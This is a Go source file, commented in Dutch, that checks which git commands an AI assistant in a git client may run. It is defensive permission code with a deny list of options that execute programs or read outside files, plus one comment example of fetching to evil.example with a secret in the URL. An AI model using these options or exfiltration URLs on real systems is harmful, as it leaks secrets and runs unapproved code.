package assistant

import (
	"errors"
	"fmt"
	"slices"
	"strings"

	"git-client-mx/internal/textutil"
)

// Class is wat een git-commando met de repository doet.
type Class string

// De klassen, van onschuldig tot gevaarlijk.
const (
	// ClassRead leest alleen; mag altijd.
	ClassRead Class = "read"
	// ClassChange verandert de repository, maar het herstelpunt zet het terug. Mag als het in het
	// goedgekeurde plan staat.
	ClassChange Class = "change"
	// ClassDanger gaat naar buiten (push) of is niet terug te zetten (niet-gevolgde bestanden
	// weggooien, een branch met eigen commits verwijderen): vraagt elke keer opnieuw.
	ClassDanger Class = "danger"
)

// Verdict is het oordeel over een commando.
type Verdict struct {
	Class Class
	// Reason zegt bij ClassDanger wat er gebeurt, voor de vraag aan de gebruiker.
	Reason string
}

const (
	maxArgs   = 60
	maxArgLen = 2000
)

// readOnly zijn subcommando's die alleen lezen, met welke argumenten ook.
var readOnly = []string{
	"status", "log", "show", "diff", "rev-parse", "rev-list", "ls-files", "ls-tree", "cat-file", "merge-base",
	"describe", "shortlog", "blame", "for-each-ref", "name-rev", "count-objects", "check-ignore", "check-attr",
	"grep", "whatchanged", "version", "cherry", "show-ref", "var",
}

// range-diff staat hier bewust niet: het start de textconv-filters van de repository (git 2.43) en kent geen optie om dat uit te zetten
// (--no-textconv wordt genegeerd, en wat na "--" staat is een pathspec). Zonder plan of vraag mag Claude het dus niet draaien.

// changing zijn subcommando's die de repository veranderen, terug te zetten met het herstelpunt.
var changing = []string{
	"add", "rm", "mv", "restore", "reset", "checkout", "switch", "commit", "merge", "rebase", "cherry-pick",
	"revert", "fetch", "pull",
}

// forbiddenAnywhere zijn opties die bij geen enkel commando mogen: ze starten andere programma's,
// schrijven buiten de repository, lezen buiten de repository, of slaan hooks over. Zo ook
// --open-files-in-pager (grep -O start een programma via de shell), en --contents en
// --ignore-revs-file: blame leest dan een bestand van buiten de repository en zet de inhoud in
// zijn uitvoer of foutmelding.
var forbiddenAnywhere = []string{
	"--exec", "--upload-pack", "--receive-pack", "--config", "--output", "--git-dir", "--work-tree",
	"--namespace", "--no-index", "--no-verify", "--ext-diff", "--edit-todo", "--mirror",
	"--open-files-in-pager", "--contents", "--ignore-revs-file",
	// --textconv laat git een filter uit de config of .gitattributes van de repository uitvoeren; de runner zet
	// --no-textconv erbij, maar een latere --textconv zou die weer opheffen.
	"--textconv",
	// --pathspec-from-file leest de paden uit een bestand van overal, en een regel die geen pad is staat in de foutmelding.
	"--pathspec-from-file", "--pathspec-file-nul",
}

// fullOptions zijn bestaande opties die ook het begin van een verboden optie zijn: --edit is geen
// afkorting van --edit-todo, --ignore-rev niet van --ignore-revs-file, en --text (-a: behandel elk
// bestand als tekst, bij diff, log, show en grep) niet van --textconv.
var fullOptions = []string{"--edit", "--ignore-rev", "--text"}

// interactive zijn subcommando's waar -i, -p, --interactive en --patch om antwoorden vragen; daar is
// niemand om te antwoorden. Bij log, show en diff is -p gewoon de diff tonen, en bij stash show en
// stash list ook (asksQuestions).
var interactive = []string{"add", "checkout", "reset", "restore", "stash", "commit", "clean", "rebase"}

// asksQuestions zegt of sub met deze argumenten om antwoorden vraagt. Bij stash doet alleen het
// opbergen dat (push, save, of zonder subcommando); show en list tonen met -p de diff.
func asksQuestions(sub string, rest []string) bool {
	if !slices.Contains(interactive, sub) || !hasAny(rest, "-i", "-p", "--interactive", "--patch") {
		return false
	}

	return sub != "stash" || (rest[0] != "show" && rest[0] != "list")
}

// outsideWorktree zegt of name een pad is dat buiten de werkmap kan liggen: absoluut, met een
// schijfletter, of met een deel "..". Het kijkt naar de vorm, niet naar de schijf: Check kent de map
// van de repository niet. Een bereik als main..feature heeft geen deel dat alleen ".." is.
func outsideWorktree(name string) bool {
	if strings.HasPrefix(name, "/") || strings.HasPrefix(name, "\\") {
		return true
	}
	// "C:/…" en "C:bestand"; een branch van één letter met een pad erachter (a:bestand) valt er ook onder.
	if len(name) > 1 && name[1] == ':' && (name[0]|0x20) >= 'a' && (name[0]|0x20) <= 'z' {
		return true
	}

	return slices.Contains(strings.FieldsFunc(name, func(r rune) bool { return r == '/' || r == '\\' }), "..")
}

// Check zegt wat args doet (args begint met het subcommando, zonder "git"), of waarom het niet mag.
// De fout is Engels: hij gaat naar Claude.
func Check(args []string) (Verdict, error) {
	if len(args) == 0 {
		return Verdict{}, errors.New("give the git subcommand and its arguments, without \"git\"")
	}
	if len(args) > maxArgs {
		return Verdict{}, fmt.Errorf("at most %d arguments", maxArgs)
	}
	for _, arg := range args {
		if len(arg) > maxArgLen || strings.ContainsAny(arg, "\x00\n\r") {
			return Verdict{}, fmt.Errorf("an argument is too long or contains a line break: %q", textutil.Cut(arg, 80))
		}
		for _, option := range forbiddenAnywhere {
			// Ook varianten als --config-env en --exec-path, en afkortingen als --upload-p of --conte,
			// die git als de hele optie leest.
			if strings.HasPrefix(arg, option) || (abbreviates(arg, option) && !slices.Contains(fullOptions, optionName(arg))) {
				return Verdict{}, fmt.Errorf("the option %s is not allowed here", option)
			}
		}
	}

	sub, rest := args[0], args[1:]
	if strings.HasPrefix(sub, "-") {
		return Verdict{}, errors.New("start with the subcommand; global options such as -c or -C are not allowed")
	}
	if asksQuestions(sub, rest) {
		return Verdict{}, errors.New("interactive options (-i, -p, --interactive, --patch) are not possible: nobody can answer git's questions")
	}

	// Korte opties kunnen samen in één argument staan ("-nm", "-xmake"); git leest ze los.
	switch {
	case sub == "grep" && hasShort(rest, "O"):
		return Verdict{}, errors.New("grep -O runs a program; that is not allowed (give a pattern as a separate argument after -e)")
	case sub == "grep" && (hasShort(rest, "f") || hasAny(rest, "--file") || anyPrefix(rest, "--file=")):
		// Een patroon uit dat bestand dat geen geldige regex is, staat in de foutmelding.
		return Verdict{}, errors.New("grep -f reads patterns from a file outside the repository; that is not allowed (give each pattern after -e, as a separate argument)")
	case sub == "blame" && hasShort(rest, "S"):
		// blame -S <bestand> zet elke regel van dat bestand in een foutmelding ("bad graft data").
		return Verdict{}, errors.New("blame -S reads a file outside the repository; that is not allowed")
	case sub == "cat-file" && hasAny(rest, "--filters"):
		// --filters laat git de smudge-filter uit de config van de repository uitvoeren.
		return Verdict{}, errors.New("cat-file --filters runs a filter from the repository config; that is not allowed")
	case sub == "diff" && slices.ContainsFunc(positional(rest), outsideWorktree):
		// Met een pad buiten de werkmap schakelt diff zelf over op --no-index en toont dan elk bestand op schijf.
		return Verdict{}, errors.New("diff takes paths inside the repository, relative to its root; an absolute path or one with .. is not allowed")
	case slices.Contains(readOnly, sub):
		return Verdict{Class: ClassRead}, nil
	case (sub == "commit" || sub == "tag" || sub == "merge") && readsMessageFile(sub, rest):
		// -F en --template lezen een bestand van overal en zetten de inhoud in het bericht; git log
		// toont die daarna.
		return Verdict{}, fmt.Errorf("%s -F/--file and -t/--template read a file outside the repository; that is not allowed (give the text with -m)", sub)
	case sub == "commit" && hasShort(rest, "n"):
		return Verdict{}, errors.New("commit -n skips the hooks; that is not allowed (give -m and the message as separate arguments)")
	case sub == "rebase" && hasShort(rest, "x"):
		return Verdict{}, errors.New("rebase -x runs commands; that is not allowed")
	case sub == "fetch" || sub == "pull":
		if err := checkFetchTarget(sub, rest); err != nil {
			return Verdict{}, err
		}

		return Verdict{Class: ClassChange}, nil
	case slices.Contains(changing, sub):
		return Verdict{Class: ClassChange}, nil
	}

	switch sub {
	case "branch":
		return checkBranch(rest)
	case "tag":
		return checkTag(rest)
	case "stash":
		return checkStash(rest)
	case "config":
		return checkConfig(rest)
	case "remote":
		return checkRemote(rest)
	case "reflog":
		// Alleen wat leest. Expire, delete, drop en write veranderen de reflog, en een onbekend eerste
		// woord kan in een nieuwere git ook zo'n subcommando zijn.
		if len(rest) == 0 || strings.HasPrefix(rest[0], "-") || slices.Contains([]string{"show", "list", "exists"}, rest[0]) {
			return Verdict{Class: ClassRead}, nil
		}

		return Verdict{}, errors.New("only reading the reflog is allowed (reflog, reflog show <ref>, list, exists): it is how lost work is found again")
	case "submodule":
		if len(rest) == 0 || rest[0] == "status" || rest[0] == "summary" {
			return Verdict{Class: ClassRead}, nil
		}

		return Verdict{}, errors.New("only submodule status and summary are allowed")
	case "clean":
		if cleanDryRun(rest) {
			return Verdict{Class: ClassRead}, nil
		}

		return Verdict{Class: ClassDanger, Reason: "Deletes untracked files; the restore point does not keep ignored or very large ones."}, nil
	case "push":
		target, err := checkPushTarget(rest)
		if err != nil {
			return Verdict{}, err
		}
		reason := "Pushes to " + target + "; the restore point cannot undo this."
		if hasAny(rest, "-f", "--force", "--force-with-lease", "--force-if-includes") || anyPrefix(rest, "+", "--force-with-lease=") {
			reason = "Force-pushes to the remote: commits there may be lost."
		}
		if hasAny(rest, "-d", "--delete") || anyPrefix(rest, ":") {
			reason = "Deletes something on the remote."
		}

		return Verdict{Class: ClassDanger, Reason: reason}, nil
	}

	return Verdict{}, fmt.Errorf("git %s is not on the list of allowed subcommands", sub)
}

// checkBranch: lezen is een lijst. Git maakt er zelf een lijst van bij -l, --show-current of een
// filter als --contains, en weigert dan elke wijziging erbij. --sort, --format, -a en -r doen dat
// niet: met een naam erbij maakt, verwijdert of verzet git gewoon een branch.
func checkBranch(rest []string) (Verdict, error) {
	switch {
	case hasAny(rest, "-D", "-f", "--force") || hasShort(rest, "Df"):
		return Verdict{Class: ClassDanger, Reason: "Deletes or overwrites a branch, even if its commits exist nowhere else."}, nil
	case hasAny(rest, "-d", "--delete", "-m", "--move", "-M", "-c", "--copy", "-C", "-u", "--unset-upstream", "--set-upstream-to") ||
		anyPrefix(rest, "--set-upstream-to") || hasShort(rest, "dmMcCu"):
		return Verdict{Class: ClassChange}, nil
	case len(positional(rest)) == 0 || hasOption(rest, "-l", "--list", "--show-current", "--contains", "--no-contains", "--merged", "--no-merged", "--points-at"):
		return Verdict{Class: ClassRead}, nil
	default:
		// Een nieuwe branch.
		return Verdict{Class: ClassChange}, nil
	}
}

// checkTag: net als bij branch is lezen een lijst; -n<aantal> en de filters maken er in git ook een.
func checkTag(rest []string) (Verdict, error) {
	switch {
	case hasAny(rest, "-d", "--delete", "-f", "--force") || hasShort(rest, "df"):
		return Verdict{Class: ClassDanger, Reason: "Deletes or moves a tag."}, nil
	case len(positional(rest)) == 0 || hasOption(rest, "-l", "--list", "--contains", "--no-contains", "--points-at", "--merged", "--no-merged") ||
		slices.ContainsFunc(options(rest), isLineCount):
		return Verdict{Class: ClassRead}, nil
	default:
		return Verdict{Class: ClassChange}, nil
	}
}

// cleanDryRun zegt of `git clean` met deze argumenten alleen toont wat weg zou gaan: -n of
// --dry-run, en verder alleen opties zonder waarde. Na --no-dry-run, of met een optie die een
// waarde heeft (-e eet het volgende argument op), kan het een echte clean zijn; dan vraagt de app
// het eerst.
func cleanDryRun(rest []string) bool {
	dry := false
	for _, arg := range rest {
		switch {
		case arg == "--":
			// Wat volgt zijn paden.
			return dry
		case arg == "--dry-run":
			dry = true
		case arg == "--force" || arg == "--quiet":
		case strings.HasPrefix(arg, "--"):
			return false
		case strings.HasPrefix(arg, "-") && len(arg) > 1:
			if strings.Trim(arg[1:], "dfnqxX") != "" {
				return false
			}
			if strings.Contains(arg, "n") {
				dry = true
			}
		}
	}

	return dry
}

func checkStash(rest []string) (Verdict, error) {
	if len(rest) == 0 || strings.HasPrefix(rest[0], "-") {
		// `git stash` en `git stash -u` zijn push.
		return Verdict{Class: ClassChange}, nil
	}

	switch rest[0] {
	case "list", "show":
		return Verdict{Class: ClassRead}, nil
	case "push", "save", "pop", "apply", "branch":
		return Verdict{Class: ClassChange}, nil
	case "drop", "clear":
		return Verdict{Class: ClassDanger, Reason: "Drops stashed changes."}, nil
	default:
		return Verdict{}, fmt.Errorf("git stash %s is not allowed", rest[0])
	}
}

func checkConfig(rest []string) (Verdict, error) {
	if hasAny(rest, "--add", "--unset", "--unset-all", "--replace-all", "--rename-section", "--remove-section", "--edit", "-e") {
		return Verdict{}, errors.New("changing the git config is not allowed")
	}
	// Met --file of --blob leest git elk bestand als config, ook buiten de repository.
	if hasShort(rest, "f") || slices.ContainsFunc(rest, func(arg string) bool {
		return strings.HasPrefix(arg, "--file") || strings.HasPrefix(arg, "--blob") || abbreviates(arg, "--file") || abbreviates(arg, "--blob")
	}) {
		return Verdict{}, errors.New("only the config of this repository and of the user can be read; --file, -f and --blob are not allowed")
	}
	if len(rest) > 0 && (rest[0] == "get" || rest[0] == "list") {
		return Verdict{Class: ClassRead}, nil
	}
	if hasAny(rest, "--list", "-l") || anyPrefix(rest, "--get") {
		return Verdict{Class: ClassRead}, nil
	}

	return Verdict{}, errors.New("only reading the config is allowed (config --get, --list)")
}

// checkFetchTarget weigert bij fetch en pull een argument dat een adres is in plaats van de naam van
// een remote of branch: `fetch https://evil.example/<geheim>` of `pull host:pad` maakt verbinding met
// elke server, en URL, pad of query is dan een kanaal naar buiten. Het zijn alle positionele
// argumenten die gecontroleerd worden, want de waarde van een optie (`--depth 5`) is ook zo'n
// argument en we weten niet welke de repository is. Een refspec met ":" kan hierdoor niet; een
// branchnaam met "/" wel. Een naam met ".." is een pad dat naar buiten klimt (src/../../andere-repo);
// de naam van een ref mag ".." in git niet hebben.
func checkFetchTarget(sub string, rest []string) error {
	for _, name := range positional(rest) {
		if strings.Contains(name, "://") || strings.ContainsAny(name, ":\\") || strings.HasPrefix(name, ".") || strings.HasPrefix(name, "/") ||
			strings.Contains(name, "..") {
			return fmt.Errorf("%s takes the name of a remote of this repository, not a URL or path: %q", sub, textutil.Cut(name, 80))
		}
	}

	return nil
}

// checkPushTarget geeft de remote waar push naartoe gaat (voor de vraag aan de gebruiker), en weigert een adres: `push
// https://host/x HEAD` of `push --repo=…` stuurt de commits naar elke server. Het eerste positionele argument is de remote;
// wat erna komt zijn refspecs, die een ":" mogen hebben. De waarde van -o/--push-option is geen remote.
func checkPushTarget(rest []string) (string, error) {
	if hasOption(rest, "--repo") || abbreviatesAny(rest, "--repo") {
		return "", errors.New("push --repo is not allowed: push to a remote of this repository, by name")
	}

	var names []string
	for i := 0; i < len(rest); i++ {
		arg := rest[i]
		if arg == "--" {
			// Wat volgt zijn namen, ook als het met "-" begint.
			names = append(names, rest[i+1:]...)

			break
		}
		if arg == "-o" || arg == "--push-option" {
			// De waarde is geen remote.
			i++

			continue
		}
		if !strings.HasPrefix(arg, "-") {
			names = append(names, arg)
		}
	}

	for i, name := range names {
		// De naam van de remote mag geen adres zijn, ook geen pad dat met ".." naar buiten klimt; een refspec kan geen
		// "://" of begin met een pad hebben.
		isPath := strings.ContainsAny(name, ":\\") || strings.HasPrefix(name, ".") || strings.HasPrefix(name, "/") || strings.Contains(name, "..")
		if strings.Contains(name, "://") || (i == 0 && isPath) {
			return "", fmt.Errorf("push takes the name of a remote of this repository, not a URL or path: %q", textutil.Cut(name, 80))
		}
	}

	if len(names) == 0 {
		return "the default remote", nil
	}

	return "the remote " + textutil.Cut(names[0], 80), nil
}

// abbreviatesAny zegt of een van args een afkorting van option is.
func abbreviatesAny(args []string, option string) bool {
	return slices.ContainsFunc(args, func(arg string) bool { return abbreviates(arg, option) })
}

func checkRemote(rest []string) (Verdict, error) {
	if len(rest) == 0 || hasAny(rest, "-v", "--verbose") && len(rest) == 1 {
		return Verdict{Class: ClassRead}, nil
	}
	if rest[0] == "get-url" {
		return Verdict{Class: ClassRead}, nil
	}
	if rest[0] == "show" {
		// Een naam die git niet kent, is voor git een adres: `remote show https://…` of
		// `remote show host:pad` maakt verbinding met elke server, en kan zo gegevens wegsturen.
		for _, name := range positional(rest[1:]) {
			if strings.ContainsAny(name, ":/\\") || strings.HasPrefix(name, ".") {
				return Verdict{}, fmt.Errorf("remote show takes the name of a remote of this repository, not a URL or path: %q", textutil.Cut(name, 80))
			}
		}

		return Verdict{Class: ClassRead}, nil
	}

	return Verdict{}, errors.New("only reading remotes is allowed (remote -v, remote show, remote get-url)")
}

// hasAny zegt of een van options in args staat, een lange optie ook afgekort zoals git die leest
// ("--del" is --delete). Check gebruikt het alleen om iets strenger te maken: een te ruime
// herkenning kan dus geen kwaad.
func hasAny(args []string, options ...string) bool {
	return slices.ContainsFunc(args, func(arg string) bool {
		return slices.ContainsFunc(options, func(option string) bool {
			return arg == option || (strings.HasPrefix(option, "--") && abbreviates(arg, option))
		})
	})
}

func anyPrefix(args []string, prefixes ...string) bool {
	return slices.ContainsFunc(args, func(arg string) bool {
		return slices.ContainsFunc(prefixes, func(prefix string) bool { return strings.HasPrefix(arg, prefix) })
	})
}

// options zijn de argumenten voor "--": daarna komen alleen paden.
func options(args []string) []string {
	if i := slices.Index(args, "--"); i >= 0 {
		return args[:i]
	}

	return args
}

// hasOption zegt of een van names voor "--" staat, eventueel met "=waarde".
func hasOption(args []string, names ...string) bool {
	return slices.ContainsFunc(options(args), func(arg string) bool {
		return slices.ContainsFunc(names, func(name string) bool { return arg == name || strings.HasPrefix(arg, name+"=") })
	})
}

// hasShort zegt of een argument met korte opties een van letters bevat: git leest "-nm" als -n -m,
// en "-xmake" als -x met de waarde make. Ook na "--" telt het mee, want "--" kan de waarde van een
// optie zijn (-m --). Een waarde die met "-" begint, telt ook mee; dat is strenger dan git.
func hasShort(args []string, letters string) bool {
	return slices.ContainsFunc(args, func(arg string) bool {
		return len(arg) > 1 && arg[0] == '-' && arg[1] != '-' && strings.ContainsAny(arg[1:], letters)
	})
}

// readsMessageFile zegt of commit of tag een bericht uit een bestand haalt: -F/--file, en bij commit
// ook -t/--template. Ook gebundeld (-aF), met de waarde eraan (-Fpad) en als afkorting (--fi, --templ).
// Het kijkt ook na "--": dat kan de waarde van een optie zijn (-m -- -F bestand), en dan leest git wat
// volgt gewoon als opties. Een pad dat zelf -F… heet kan daardoor niet mee; dat is strenger dan git.
func readsMessageFile(sub string, rest []string) bool {
	// Korte opties met een waarde: wat erna in hetzelfde argument staat, is die waarde ("-mFix").
	// -n heeft geen waarde (commit/merge: --no-verify, --no-stat) of een getal (tag): "-nF" is -n -F.
	withValue, banned := "mFuS", "F"
	longs := []string{"--file"}
	switch sub {
	case "commit":
		banned += "t"
		withValue += "Cct"
		longs = append(longs, "--template")
	case "merge":
		// -s (strategie) en -X (strategie-optie) hebben ook een waarde: "-XFoo" is geen -F.
		withValue += "sX"
	}

	for _, arg := range rest {
		if strings.HasPrefix(arg, "-") && !strings.HasPrefix(arg, "--") {
			for _, letter := range arg[1:] {
				if strings.ContainsRune(banned, letter) {
					return true
				}
				if strings.ContainsRune(withValue, letter) {
					break
				}
			}
		}
	}

	return hasAny(rest, longs...) || anyPrefix(rest, "--file=", "--template=")
}

// optionName is de naam van een lange optie zonder waarde: "--sort" uit "--sort=-date". Leeg als
// arg geen lange optie is.
func optionName(arg string) string {
	if !strings.HasPrefix(arg, "--") || arg == "--" {
		return ""
	}
	name, _, _ := strings.Cut(arg, "=")

	return name
}

// abbreviates zegt of arg een afkorting van option is: git leest "--upload-p" als --upload-pack.
func abbreviates(arg, option string) bool {
	name := optionName(arg)

	return len(name) > 2 && len(name) < len(option) && strings.HasPrefix(option, name)
}

// isLineCount is -n of -n<aantal> van git tag.
func isLineCount(arg string) bool {
	count, ok := strings.CutPrefix(arg, "-n")

	return ok && strings.Trim(count, "0123456789") == ""
}

// positional zijn de argumenten die geen optie zijn.
func positional(args []string) []string {
	var list []string
	for i, arg := range args {
		if arg == "--" {
			// Na "--" is alles een naam of pad, ook wat met "-" begint.
			return append(list, args[i+1:]...)
		}
		if !strings.HasPrefix(arg, "-") {
			list = append(list, arg)
		}
	}

	return list
}
